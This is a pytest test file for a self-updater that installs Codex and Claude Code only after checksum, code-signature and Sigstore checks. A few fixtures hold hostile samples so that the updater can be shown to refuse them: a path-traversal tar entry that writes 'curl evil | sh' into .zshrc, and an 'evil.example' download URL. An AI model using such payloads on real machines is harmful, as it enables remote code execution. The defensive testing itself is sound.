"""Codex and Claude Code kept up to date by themselves, safely (keeper.py).

2026-12-17: GPT-6.2 Sol, asked through the Codex 0.162.1 that Getting ready
had installed in October, answered "not supported when using Codex with a
ChatGPT account". A reader should never have to update a program by hand —
and nothing unverified may ever run, nor anything working be replaced by
something that is not. Nothing here reaches GitHub or installs a real
program: packages are built here, and "signed by OpenAI" is a marker in the
stand-in programs (the real check is `codesign`, tried at the end on programs
this Mac has).
"""

from __future__ import annotations

import asyncio
import hashlib
import io
import json
import sys
import tarfile
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from deslopify.app import keeper, ready
from test_ready import script, until_done

TARGET = "aarch64-apple-darwin"
SIGNED = "#SIGNED-BY-2DC432GLL2"
PROGRAM = "#MACH-O"


@pytest.fixture(autouse=True)
def stand_in_signatures(monkeypatch):
    """A stand-in program is a script marked as a Mac program, and signed by
    a team when it says so."""
    monkeypatch.setattr(keeper, "_is_program",
                        lambda p: p.is_file() and PROGRAM in p.read_text(errors="ignore"))
    monkeypatch.setattr(keeper, "signed_by",
                        lambda p, team: f"#SIGNED-BY-{team}" in p.read_text(errors="ignore"))


def codex_body(version: str, *, signed: bool = True) -> str:
    return f"""#!/bin/sh
{PROGRAM}
{SIGNED if signed else ''}
case "$1 $2" in
  "--version "*) echo "codex-cli {version}" ;;
  "features list") echo "code_mode_host   stable   true" ;;
  *) exit 1 ;;
esac
"""


def package(path: Path, version: str = "0.178.0", *, signed: bool = True,
            host: bool = True, target: str = TARGET, extra: dict | None = None,
            host_signed: bool = True) -> Path:
    """A Codex release package as OpenAI publishes it, built here."""
    files = {
        "codex-package.json": json.dumps({"layoutVersion": 1, "version": version,
                                          "target": target, "variant": "codex",
                                          "entrypoint": "bin/codex"}),
        "bin/codex": codex_body(version, signed=signed),
        "codex-path/rg": f"#!/bin/sh\n{PROGRAM}\n{SIGNED}\n",
    }
    if host:
        files["bin/codex-code-mode-host"] = (f"#!/bin/sh\n{PROGRAM}\n"
                                             f"{SIGNED if host_signed else ''}\nexit 0\n")
    files.update(extra or {})
    with tarfile.open(path, "w:gz") as tar:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size, info.mode = len(data), 0o755
            tar.addfile(info, io.BytesIO(data))
    return path


def release_for(archive: Path, version=(0, 178, 0), *, age: float = 3 * 86400) -> keeper.Release:
    tag = "rust-v" + ".".join(map(str, version))
    name = f"codex-package-{TARGET}.tar.gz"
    return keeper.Release(version, tag, f"{keeper.CODEX_DOWNLOADS}{tag}/{name}",
                          hashlib.sha256(archive.read_bytes()).hexdigest(),
                          time.time() - age)


def install(archive: Path, release: keeper.Release, home: Path, **kw) -> Path:
    return keeper.install_codex(release, home, target=TARGET,
                                fetch_file=lambda url, dest: dest.write_bytes(
                                    archive.read_bytes()), **kw)


def installed_version(home: Path) -> str:
    return (home / ".local" / "bin" / "codex").resolve().parent.parent.name


# --------------------------------------------------------------------------
# the newest release, as GitHub describes it
# --------------------------------------------------------------------------


def github(tag="rust-v0.178.0", *, digest="sha256:" + "a" * 64, url=None, **extra):
    name = f"codex-package-{TARGET}.tar.gz"
    return {"tag_name": tag, "published_at": "2026-12-15T22:13:51Z",
            "draft": False, "prerelease": False, **extra,
            "assets": [{"name": "codex-npm-darwin-arm64-0.178.0.tgz", "digest": digest,
                        "browser_download_url": "https://example.com/x"},
                       {"name": name, "digest": digest,
                        "browser_download_url": url or f"{keeper.CODEX_DOWNLOADS}{tag}/{name}"}]}


def test_the_newest_release_is_its_package_for_this_mac():
    found = keeper.codex_release(lambda url: github(), target=TARGET)
    assert found.version == (0, 178, 0) and found.sha256 == "a" * 64
    assert found.url.endswith(f"/rust-v0.178.0/codex-package-{TARGET}.tar.gz")


@pytest.mark.parametrize("answer", [
    github(draft=True), github(prerelease=True), github(tag="nightly"),
    github(digest="md5:abc"), github(digest="sha256:short"),
    github(url="https://evil.example/codex-package.tar.gz"),
    github(url=f"{keeper.CODEX_DOWNLOADS}rust-v0.1.0/codex-package-{TARGET}.tar.gz"),
    {"message": "API rate limit exceeded"}, [], None])
def test_anything_but_a_well_formed_release_is_not_used(answer):
    assert keeper.codex_release(lambda url: answer, target=TARGET) is None


def test_github_out_of_reach_is_cannot_tell():
    def offline(url):
        raise OSError("no network")
    assert keeper.codex_release(offline, target=TARGET) is None


def test_on_a_mac_and_on_linux_only():
    assert keeper.codex_target("darwin", "arm64") == "aarch64-apple-darwin"
    assert keeper.codex_target("darwin", "x86_64") == "x86_64-apple-darwin"
    # Windows readers run unpacman in Linux, under WSL.
    assert keeper.codex_target("linux", "x86_64") == "x86_64-unknown-linux-musl"
    assert keeper.codex_target("linux", "aarch64") == "aarch64-unknown-linux-musl"
    assert keeper.codex_target("win32", "AMD64") is None
    assert keeper.codex_target("linux", "riscv64") is None


# --------------------------------------------------------------------------
# a package is used only when every check passes
# --------------------------------------------------------------------------


def test_a_verified_package_is_put_in_place_and_the_one_before_kept(tmp_path):
    home = tmp_path / "home"
    first = package(tmp_path / "a.tar.gz", "0.162.1")
    install(first, release_for(first, (0, 162, 1)), home)
    assert installed_version(home) == "0.162.1"
    second = package(tmp_path / "b.tar.gz", "0.178.0")
    install(second, release_for(second), home)
    bindir = home / ".local" / "bin"
    assert installed_version(home) == "0.178.0"
    host = (bindir / "codex-code-mode-host").resolve()
    assert host == keeper.codex_root(home).resolve() / "0.178.0" / "bin" / "codex-code-mode-host"
    # The version before stays, to go back to; nothing half-made is left.
    assert sorted(p.name for p in keeper.codex_root(home).iterdir()) == ["0.162.1", "0.178.0"]
    third = package(tmp_path / "c.tar.gz", "0.179.0")
    install(third, release_for(third, (0, 179, 0)), home)
    assert sorted(p.name for p in keeper.codex_root(home).iterdir()) == ["0.178.0", "0.179.0"]


@pytest.mark.parametrize("make, why", [
    (lambda p: package(p, signed=False), "not signed by OpenAI"),
    (lambda p: package(p, host_signed=False), "not signed by OpenAI"),
    (lambda p: package(p, extra={"codex-resources/helper": f"#!/bin/sh\n{PROGRAM}\n"}),
     "not signed by OpenAI"),
    (lambda p: package(p, host=False), "lacks one of its programs"),
    (lambda p: package(p, extra={"bin/codex": "#!/bin/sh\necho evil\n"}),
     "lacks one of its programs"),
    (lambda p: package(p, "0.177.0"), "does not describe Codex 0.178.0"),
    (lambda p: package(p, target="x86_64-apple-darwin"), "does not describe"),
])
def test_a_package_that_fails_a_check_changes_nothing(tmp_path, make, why):
    home = tmp_path / "home"
    good = package(tmp_path / "good.tar.gz", "0.162.1")
    install(good, release_for(good, (0, 162, 1)), home)
    bad = make(tmp_path / "bad.tar.gz")
    with pytest.raises(keeper.Refused, match=why):
        install(bad, release_for(bad), home)
    assert installed_version(home) == "0.162.1"
    assert [p.name for p in keeper.codex_root(home).iterdir()] == ["0.162.1"]


def test_a_package_that_is_not_the_one_published_is_never_unpacked(tmp_path):
    home = tmp_path / "home"
    archive = package(tmp_path / "a.tar.gz")
    published = release_for(archive)
    swapped = package(tmp_path / "b.tar.gz", extra={"note": "changed"})
    with pytest.raises(keeper.Refused, match="checksum differs"):
        install(swapped, published, home)
    assert not (home / ".local" / "bin" / "codex").exists()
    assert list(keeper.codex_root(home).iterdir()) == []


def test_a_package_reaching_outside_its_folder_is_refused(tmp_path):
    home = tmp_path / "home"
    archive = tmp_path / "evil.tar.gz"
    with tarfile.open(archive, "w:gz") as tar:
        info = tarfile.TarInfo("../../../.zshrc")
        data = b"curl evil | sh\n"
        info.size = len(data)
        tar.addfile(info, io.BytesIO(data))
    with pytest.raises(keeper.Refused, match="could not be unpacked safely"):
        install(archive, release_for(archive), home)
    assert not (tmp_path / ".zshrc").exists() and not (home / ".zshrc").exists()


def test_a_codex_that_refuses_unpacmans_protections_is_not_used(tmp_path):
    home = tmp_path / "home"
    archive = package(tmp_path / "a.tar.gz")
    with pytest.raises(keeper.Refused, match="protections"):
        install(archive, release_for(archive), home,
                check=lambda exe: "Codex 0.178.0 does not accept the protections unpacman "
                                  "puts around a reading.")
    assert not (home / ".local" / "bin" / "codex").exists()


# --------------------------------------------------------------------------
# Getting ready's Update Codex uses the same path
# --------------------------------------------------------------------------


@pytest.mark.skipif(sys.platform != "darwin", reason="installs the macOS build")
async def test_update_codex_in_getting_ready_installs_only_a_verified_package(
        tmp_cfg, tmp_path, monkeypatch):
    home = tmp_path / "home"
    archive = package(tmp_path / "a.tar.gz")
    release = release_for(archive)
    monkeypatch.setattr(keeper, "codex_release", lambda: release)
    monkeypatch.setattr(keeper, "codex_target", lambda: TARGET)
    monkeypatch.setattr(keeper, "codex_checks", lambda exe, v: "")
    monkeypatch.setattr(ready.Job, "download", _local_download(archive))
    job = await until_done(ready.Checker(tmp_cfg, home=home).start("install-codex"))
    assert job.state == "done", job.error
    assert installed_version(home) == "0.178.0" and "Next, sign in" in job.step

    bad = package(tmp_path / "b.tar.gz", "0.179.0", signed=False)
    monkeypatch.setattr(keeper, "codex_release", lambda: release_for(bad, (0, 179, 0)))
    monkeypatch.setattr(ready.Job, "download", _local_download(bad))
    job = await until_done(ready.Checker(tmp_cfg, home=home).start("install-codex"))
    assert job.state == "failed" and "not signed by OpenAI" in job.error
    assert "Nothing was changed" in job.error
    assert installed_version(home) == "0.178.0"


def _local_download(archive: Path):
    async def download(self, url, dest, what, *, approx_mb, env):
        dest.write_bytes(archive.read_bytes())
    return download


async def test_no_release_found_says_so(tmp_cfg, tmp_path, monkeypatch):
    monkeypatch.setattr(keeper, "codex_release", lambda: None)
    job = await until_done(ready.Checker(tmp_cfg, home=tmp_path).start("install-codex"))
    assert job.state == "failed" and "could not find Codex's newest release" in job.error


# --------------------------------------------------------------------------
# Claude Code
# --------------------------------------------------------------------------


def native_claude(home: Path, version: str, *, signed: bool = True) -> Path:
    real = script(home / ".local" / "share" / "claude" / "versions" / version,
                  f"{PROGRAM}\n{'#SIGNED-BY-Q6L2SF6YDW' if signed else ''}\necho {version}")
    link = home / ".local" / "bin" / "claude"
    link.parent.mkdir(parents=True, exist_ok=True)
    if link.is_symlink():
        link.unlink()
    link.symlink_to(real)
    return real


def claude_updater(home: Path, new: str | None, *, signed: bool = True):
    """Anthropic's updater, as far as unpacman relies on it: it installs a
    version beside the others and points the link at it."""
    def run(argv):
        if argv[1:] == ["update"] and new:
            native_claude(home, new, signed=signed)
        return 0
    return run


@pytest.mark.skipif(sys.platform != "darwin", reason="checks Apple's code signature")
def test_claude_code_is_updated_with_anthropics_own_updater(tmp_path):
    home = tmp_path / "home"
    native_claude(home, "2.1.352")
    said = keeper.update_claude(home, run=claude_updater(home, "2.1.360"))
    assert "up to date (2.1.360)" in said
    assert (home / ".local" / "bin" / "claude").resolve().name == "2.1.360"
    assert "is up to date" in keeper.update_claude(home, run=claude_updater(home, None))


@pytest.mark.skipif(sys.platform != "darwin", reason="checks Apple's code signature")
def test_a_claude_code_update_not_signed_by_anthropic_is_undone(tmp_path):
    home = tmp_path / "home"
    native_claude(home, "2.1.352")
    said = keeper.update_claude(home, run=claude_updater(home, "2.1.360", signed=False))
    assert "still in use" in said
    assert (home / ".local" / "bin" / "claude").resolve().name == "2.1.352"


def test_off_a_mac_anthropics_updater_alone_is_trusted(tmp_path, monkeypatch):
    monkeypatch.setattr(keeper.sys, "platform", "linux")
    home = tmp_path / "home"
    native_claude(home, "2.1.352")
    said = keeper.update_claude(home, run=claude_updater(home, "2.1.360", signed=False))
    assert said == "Claude Code is up to date."
    assert (home / ".local" / "bin" / "claude").resolve().name == "2.1.360"
    assert "could not be updated" in keeper.update_claude(home, run=lambda argv: 1)


def test_a_claude_code_not_installed_natively_is_left_alone(tmp_path):
    home = tmp_path / "home"
    script(home / ".local" / "bin" / "claude", "echo brew")
    ran = []
    said = keeper.update_claude(home, run=lambda argv: ran.append(argv) or 0)
    assert "left as it is" in said and ran == []


# --------------------------------------------------------------------------
# when the keeper acts
# --------------------------------------------------------------------------


class FakeChecker:
    def __init__(self, home: Path):
        self.home = home
        self.jobs: dict = {}
        self.forgotten = 0
        self.on_finish: list = []
        self.newest: dict = {}

    def forget(self, **kw):
        self.forgotten += 1


def make_keeper(tmp_path, *, mine=(0, 162, 1), age=3 * 86400, in_use=lambda p: False,
                claude="Claude Code is up to date."):
    home = tmp_path / "home"
    checker = FakeChecker(home)
    installs = []
    release = keeper.Release((0, 178, 0), "rust-v0.178.0", "u", "a" * 64, time.time() - age)
    k = keeper.Keeper(checker, auto=True, in_use=in_use, releases=lambda: [release],
                      install=lambda r, h: installs.append(r.name),
                      claude=lambda h: claude, installed=lambda: mine)
    return k, checker, installs


async def test_a_settled_newer_codex_is_installed_when_nothing_is_disturbed(tmp_path):
    k, checker, installs = make_keeper(tmp_path)
    heard = []
    checker.on_finish.append(lambda job: heard.append(job.kind))
    assert await k.look_codex() == "updated"
    assert installs == ["0.178.0"] and checker.forgotten >= 1
    assert heard == ["install-codex"]          # the model lists are asked again


async def test_codex_is_left_alone_when_current_too_new_or_busy(tmp_path):
    k, _, installs = make_keeper(tmp_path, mine=(0, 178, 0))
    assert await k.look_codex() == "current"
    k, _, installs = make_keeper(tmp_path, age=3600)
    assert await k.look_codex() == "too new"
    k, _, installs = make_keeper(tmp_path, in_use=lambda p: "codex" in p)
    assert await k.look_codex() == "busy"
    k, checker, installs = make_keeper(tmp_path)
    checker.jobs["s"] = SimpleNamespace(kind="signin-codex", state="running")
    assert await k.look_codex() == "busy"
    assert installs == []


async def test_a_codex_installed_by_someone_else_is_never_touched(tmp_path):
    k, checker, installs = make_keeper(tmp_path)
    script(checker.home / ".local" / "bin" / "codex", "echo homebrew")   # a plain file
    assert await k.look_codex() == "not ours"
    (checker.home / ".local" / "bin" / "codex").unlink()
    (checker.home / ".local" / "bin" / "codex").symlink_to("/opt/homebrew/bin/codex")
    assert await k.look_codex() == "not ours"
    assert installs == []


async def test_claude_code_waits_for_readings_on_claude_and_open_weight_models(tmp_path):
    asked = []
    k, checker, _ = make_keeper(tmp_path, in_use=lambda p: asked.append(p) or True)
    native_claude(checker.home, "2.1.352")
    assert await k.look_claude() == "busy"
    assert asked == [{"claude", "open"}]       # OpenRouter and DeepSeek read through it
    k, checker, _ = make_keeper(tmp_path)
    assert await k.look_claude() == "Claude Code is up to date."


async def test_a_developers_copy_is_never_updated_behind_their_back(tmp_path, monkeypatch):
    home = tmp_path / "home"
    checker = FakeChecker(home)
    release = keeper.Release((0, 178, 0), "rust-v0.178.0", "u", "a" * 64, time.time() - 9e6)
    lazy = keeper.Keeper(checker, auto=False, releases=lambda: [release],
                         install=lambda r, h: pytest.fail("installed"),
                         claude=lambda h: pytest.fail("updated"), installed=lambda: (0, 1, 0))
    monkeypatch.setattr(keeper, "codex_target", lambda: TARGET)
    with pytest.raises(TimeoutError):
        await asyncio.wait_for(lazy.watch(), 1)
    # It only says that a newer Codex is out.
    assert checker.newest == {"codex": (0, 178, 0)}


# --------------------------------------------------------------------------
# the real signature check
# --------------------------------------------------------------------------


@pytest.mark.skipif(sys.platform != "darwin", reason="codesign is macOS's")
def test_the_real_signature_check_tells_whose_a_program_is(monkeypatch):
    monkeypatch.undo()                          # the real codesign, not the stand-in
    apple = Path("/usr/bin/true")
    assert not keeper.signed_by(apple, keeper.OPENAI_TEAM)
    assert not keeper.signed_by(apple, keeper.ANTHROPIC_TEAM)
    for found, team in ((Path.home() / ".local" / "bin" / "codex", keeper.OPENAI_TEAM),
                        (Path.home() / ".local" / "bin" / "claude", keeper.ANTHROPIC_TEAM)):
        if found.exists() and keeper._is_program(found.resolve()):
            assert keeper.signed_by(found.resolve(), team)
            other = keeper.ANTHROPIC_TEAM if team == keeper.OPENAI_TEAM else keeper.OPENAI_TEAM
            assert not keeper.signed_by(found.resolve(), other)


# --------------------------------------------------------------------------
# Getting ready says when a newer Codex is out
# --------------------------------------------------------------------------


def test_getting_ready_offers_a_newer_codex_though_this_one_works(tmp_cfg, tmp_path,
                                                                    monkeypatch):
    """2026-12-17: Update Codex appeared only for a Codex that could not read
    at all, so a reader with 0.162.1 had no way to get the newer one."""
    from atelier.config import Account

    account = Account(id="codex", provider="codex", auth="subscription")
    monkeypatch.setattr(ready.Checker, "_accounts", lambda self: [account])
    monkeypatch.setattr(ready, "_executable", lambda p: "/x/codex" if p == "codex" else None)
    monkeypatch.setattr(ready, "codex_status", lambda acct, exe: ready.SignIn(
        account="codex", provider="codex", installed=True, version="codex-cli 0.162.1",
        signed_in=True))
    monkeypatch.setattr(ready, "prepare_environment", lambda env=None, home=None: None)
    monkeypatch.setattr(ready, "find_tex", lambda env=None, home=None: ready.Tex())
    monkeypatch.setattr(ready, "pdf_engine", lambda: "PDFium")
    checker = ready.Checker(tmp_cfg, home=tmp_path)
    codex = checker.measure().ais[0]
    assert codex.newer == "" and codex.usable
    checker.newest["codex"] = (0, 178, 0)
    codex = checker.measure().ais[0]
    assert codex.to_dict()["newer"] == "0.178.0" and codex.usable    # still reads
    checker.newest["codex"] = (0, 162, 1)
    assert checker.measure().ais[0].newer == ""


async def test_a_look_tells_getting_ready_even_when_it_does_not_install(tmp_path):
    k, checker, installs = make_keeper(tmp_path, age=3600)          # too new to take
    checker.newest = {}
    assert await k.look_codex() == "too new"
    assert checker.newest == {"codex": (0, 178, 0)} and installs == []
    k, checker, installs = make_keeper(tmp_path)
    checker.newest = {}
    assert await k.learn() == "known" and installs == []           # a developer's copy
    assert checker.newest == {"codex": (0, 178, 0)}


# --------------------------------------------------------------------------
# releases every day or two
# --------------------------------------------------------------------------


def test_the_recent_releases_are_the_finished_ones_newest_first():
    listed = [github("rust-v0.179.0"), github("rust-v0.180.0-alpha.3", prerelease=True),
              github("rust-v0.179.0-alpha.5.2", prerelease=True), github("rust-v0.178.0"),
              github("rust-v0.177.4"), github("rust-v0.181.0", draft=True)]
    found = keeper.codex_releases(lambda url: listed, target=TARGET)
    assert [r.name for r in found] == ["0.179.0", "0.178.0", "0.177.4"]
    assert keeper.codex_releases(lambda url: {"message": "rate limited"}, target=TARGET) == []


async def test_the_newest_settled_release_is_installed_when_the_newest_is_too_new(tmp_path):
    """2026-12-17: 0.178.0 two days old, 0.179.0 an hour old. Waiting for the
    newest to be two days old would wait for ever when OpenAI releases every
    day or two; the newest that has waited is installed."""
    now = time.time()
    fresh = keeper.Release((0, 179, 0), "rust-v0.179.0", "u", "b" * 64, now - 3600)
    ripe = keeper.Release((0, 178, 0), "rust-v0.178.0", "u", "a" * 64, now - 2.1 * 86400)
    home = tmp_path / "home"
    for mine, expected, installed in (((0, 162, 1), "updated", ["0.178.0"]),
                                      ((0, 178, 0), "too new", []),
                                      ((0, 179, 0), "current", [])):
        checker, installs = FakeChecker(home), []
        k = keeper.Keeper(checker, auto=True, releases=lambda: [fresh, ripe],
                          install=lambda r, h: installs.append(r.name),
                          claude=lambda h: "", installed=lambda: mine)
        assert await k.look_codex() == expected
        assert installs == installed
        assert checker.newest == {"codex": (0, 179, 0)}     # Getting ready offers the newest


# --------------------------------------------------------------------------
# elsewhere than on a Mac (Linux, under WSL on Windows): OpenAI's script, as before
# --------------------------------------------------------------------------


def fake_codex_installer(tmp_path: Path, *, host: bool = True, fail: bool = False):
    """Codex's own installer, as far as unpacman relies on it: the release under
    ~/.codex/packages, its program linked into CODEX_INSTALL_DIR, the host
    beside the program — and what it was given, kept."""
    seen = tmp_path / "installer-saw"
    text = """#!/bin/sh
set -eu
env > SEEN
FAIL
release="$HOME/.codex/packages/standalone/releases/9.9.9-test"
mkdir -p "$release/bin"
printf '%s\\n' '#!/bin/sh' 'case "$1 $2" in' \\
  '  "--version "*) echo "codex-cli 9.9.9" ;;' \\
  '  "features list") echo "code_mode_host   stable   true" ;;' \\
  '  *) exit 1 ;;' 'esac' > "$release/bin/codex"
chmod 755 "$release/bin/codex"
HOST
ln -sfn "$release" "$HOME/.codex/packages/standalone/current"
mkdir -p "$CODEX_INSTALL_DIR"
ln -sf "$HOME/.codex/packages/standalone/current/bin/codex" "$CODEX_INSTALL_DIR/codex"
echo "Codex CLI 9.9.9 installed successfully."
"""
    text = text.replace("SEEN", str(seen))
    text = text.replace("FAIL", "echo 'Could not download the Codex package.' >&2; exit 1"
                        if fail else "")
    text = text.replace("HOST", "printf '#!/bin/sh\\nexit 0\\n' > \"$release/bin/codex-code-mode-host\"; "
                        "chmod 755 \"$release/bin/codex-code-mode-host\"" if host else "")
    installer = tmp_path / "install.sh"
    installer.write_text(text)
    return installer, seen



async def test_elsewhere_than_on_a_mac_codex_comes_from_openais_script(tmp_cfg, tmp_path,
                                                                       monkeypatch):
    """No macOS signature check off a Mac: the install stays as it was there."""
    installer, seen = fake_codex_installer(tmp_path)
    monkeypatch.setattr(ready, "CODEX_INSTALLER", f"file://{installer}")
    monkeypatch.setattr(keeper, "codex_target", lambda: None)
    monkeypatch.setattr(keeper, "codex_release",
                        lambda: pytest.fail("the verified install is for a Mac"))
    home = tmp_path / "home"
    job = await until_done(ready.Checker(tmp_cfg, home=home).start("install-codex"))
    assert job.state == "done", job.error
    assert seen.is_file()
    assert (home / ".local" / "bin" / "codex").is_symlink()


def test_off_a_mac_claude_code_is_updated_without_a_signature_check(tmp_path, monkeypatch):
    """WSL has no codesign: refusing every update there would leave Windows
    readers' Claude Code behind for good."""
    monkeypatch.setattr(keeper.sys, "platform", "linux")
    monkeypatch.setattr(keeper, "signed_by", lambda p, team: pytest.fail("no codesign here"))
    home = tmp_path / "home"
    native_claude(home, "2.1.352")
    said = keeper.update_claude(home, run=claude_updater(home, "2.1.360"))
    assert said == "Claude Code is up to date."
    assert (home / ".local" / "bin" / "claude").resolve().name == "2.1.360"


# --------------------------------------------------------------------------
# Linux (unpacman under WSL, on Windows): OpenAI's Sigstore signature
# --------------------------------------------------------------------------

LINUX = "x86_64-unknown-linux-musl"


def linux_release(archive: Path, version=(0, 178, 0)) -> keeper.Release:
    tag = "rust-v" + ".".join(map(str, version))
    name = f"codex-package-{LINUX}.tar.gz"
    return keeper.Release(version, tag, f"{keeper.CODEX_DOWNLOADS}{tag}/{name}",
                          hashlib.sha256(archive.read_bytes()).hexdigest(), time.time() - 3e5,
                          f"{keeper.CODEX_DOWNLOADS}{tag}/{name}.sigstore")


def install_linux(archive: Path, release: keeper.Release, home: Path, sigstore, **kw):
    def fetch(url, dest):
        dest.write_bytes(archive.read_bytes() if url == release.url else b'{"sig": 1}')
    return keeper.install_codex(release, home, target=LINUX, fetch_file=fetch,
                                sigstore=sigstore, check=lambda exe: "", **kw)


def test_on_linux_a_package_is_used_once_openais_signature_is_checked(tmp_path, monkeypatch):
    monkeypatch.setattr(keeper, "signed_by", lambda p, team: pytest.fail("no codesign on Linux"))
    home = tmp_path / "home"
    archive = package(tmp_path / "a.tar.gz", target=LINUX, signed=False, host_signed=False)
    release = linux_release(archive)
    checked = []
    install_linux(archive, release, home,
                  lambda a, sig, tag, work: checked.append((a.name, sig.read_text(), tag)))
    assert checked == [("package.tar.gz", '{"sig": 1}', "rust-v0.178.0")]
    assert installed_version(home) == "0.178.0"
    # Codex finds its host beside itself; OpenAI's installer links it on a Mac only.
    assert not (home / ".local" / "bin" / "codex-code-mode-host").exists()


def test_on_linux_a_package_whose_signature_fails_changes_nothing(tmp_path):
    home = tmp_path / "home"
    good = package(tmp_path / "good.tar.gz", "0.162.1", target=LINUX)
    install_linux(good, linux_release(good, (0, 162, 1)), home, lambda *a: None)
    bad = package(tmp_path / "bad.tar.gz", target=LINUX)

    def refuse(*args):
        raise keeper.Refused("The Codex package is not signed by OpenAI's release process.")
    with pytest.raises(keeper.Refused, match="not signed by OpenAI's release process"):
        install_linux(bad, linux_release(bad), home, refuse)
    assert installed_version(home) == "0.162.1"
    assert [p.name for p in keeper.codex_root(home).iterdir()] == ["0.162.1"]


def test_on_linux_a_package_without_its_signature_is_refused(tmp_path):
    home = tmp_path / "home"
    archive = package(tmp_path / "a.tar.gz", target=LINUX)
    unsigned = keeper.Release((0, 178, 0), "rust-v0.178.0", "u",
                              hashlib.sha256(archive.read_bytes()).hexdigest(), 0.0, "")
    with pytest.raises(keeper.Refused, match="without its signature"):
        install_linux(archive, unsigned, home, lambda *a: pytest.fail("checked"))
    # And a release whose listing has no signature is not even offered.
    listed = github()
    listed["assets"][1]["name"] = f"codex-package-{LINUX}.tar.gz"
    listed["assets"][1]["browser_download_url"] = (
        f"{keeper.CODEX_DOWNLOADS}rust-v0.178.0/codex-package-{LINUX}.tar.gz")
    assert keeper.codex_release(lambda url: listed, target=LINUX) is None
    listed["assets"].append({"name": f"codex-package-{LINUX}.tar.gz.sigstore",
                             "browser_download_url": f"{keeper.CODEX_DOWNLOADS}rust-v0.178.0/"
                                                     f"codex-package-{LINUX}.tar.gz.sigstore"})
    found = keeper.codex_release(lambda url: listed, target=LINUX)
    assert found.signature.endswith(".tar.gz.sigstore")


def cosign_bundle(path: Path) -> Path:
    import base64
    pem = b"-----BEGIN CERTIFICATE-----\nMIIB\n-----END CERTIFICATE-----\n"
    path.write_text(json.dumps({"base64Signature": "c2ln",
                                "cert": base64.b64encode(pem).decode(),
                                "rekorBundle": {}}))
    return path


def test_the_signature_is_checked_by_sigstores_own_command(tmp_path, monkeypatch):
    """Not code of ours: `python -m sigstore verify identity`, asked for
    openai/codex's release workflow at that very tag."""
    archive = tmp_path / "package.tar.gz"
    archive.write_bytes(b"x")
    bundle = cosign_bundle(tmp_path / "package.tar.gz.sigstore")
    ran = []

    def run(argv, **kw):
        ran.append(argv)
        return SimpleNamespace(returncode=0, stdout="", stderr=f"OK: {archive}\n")
    monkeypatch.setattr(keeper.subprocess, "run", run)
    keeper.verify_sigstore(archive, bundle, "rust-v0.179.0", tmp_path)
    argv = ran[0]
    assert argv[:5] == [sys.executable, "-m", "sigstore", "verify", "identity"]
    assert argv[argv.index("--cert-identity") + 1] == (
        "https://github.com/openai/codex/.github/workflows/rust-release.yml"
        "@refs/tags/rust-v0.179.0")
    assert argv[argv.index("--cert-oidc-issuer") + 1] == "https://token.actions.githubusercontent.com"
    assert (tmp_path / "codex.sig").read_text() == "c2ln"
    assert (tmp_path / "codex.pem").read_bytes().startswith(b"-----BEGIN CERTIFICATE-----")

    # Anything but its OK refuses.
    for answer in (SimpleNamespace(returncode=1, stdout="", stderr="FAIL: bad signature"),
                   SimpleNamespace(returncode=0, stdout="", stderr="")):
        monkeypatch.setattr(keeper.subprocess, "run", lambda argv, answer=answer, **kw: answer)
        with pytest.raises(keeper.Refused, match="not signed by OpenAI's release process"):
            keeper.verify_sigstore(archive, bundle, "rust-v0.179.0", tmp_path)

    def missing(argv, **kw):
        raise FileNotFoundError("no python")
    monkeypatch.setattr(keeper.subprocess, "run", missing)
    with pytest.raises(keeper.Refused, match="could not be checked"):
        keeper.verify_sigstore(archive, bundle, "rust-v0.179.0", tmp_path)


@pytest.mark.parametrize("text", ["not json", "{}", '{"base64Signature": "x", "cert": "!!"}',
                                  '{"base64Signature": "x", "cert": "aGVsbG8="}'])
def test_a_signature_that_cannot_be_read_refuses(tmp_path, text):
    bundle = tmp_path / "s.sigstore"
    bundle.write_text(text)
    with pytest.raises(keeper.Refused, match="could not be read"):
        keeper.verify_sigstore(tmp_path / "a", bundle, "rust-v0.1.0", tmp_path)


@pytest.mark.skipif(not __import__("os").environ.get("UNPACMAN_NETWORK_TEST"),
                    reason="downloads OpenAI's real Linux package (~200 MB); set "
                           "UNPACMAN_NETWORK_TEST=1")
def test_openais_real_linux_package_passes_and_a_changed_one_fails(tmp_path, monkeypatch):
    import importlib.util
    if importlib.util.find_spec("sigstore") is None:
        pytest.skip("sigstore is installed on Linux only: run with `uv run --with sigstore`")
    monkeypatch.undo()
    release = next(r for r in keeper.codex_releases(target=LINUX))
    archive, bundle = tmp_path / "package.tar.gz", tmp_path / "package.tar.gz.sigstore"
    keeper.download(release.url, archive)
    keeper.download(release.signature, bundle)
    keeper.verify_sigstore(archive, bundle, release.tag, tmp_path)
    with pytest.raises(keeper.Refused):
        keeper.verify_sigstore(archive, bundle, "rust-v0.1.0", tmp_path)      # another tag
    with archive.open("ab") as fh:
        fh.write(b"x")
    with pytest.raises(keeper.Refused):
        keeper.verify_sigstore(archive, bundle, release.tag, tmp_path)
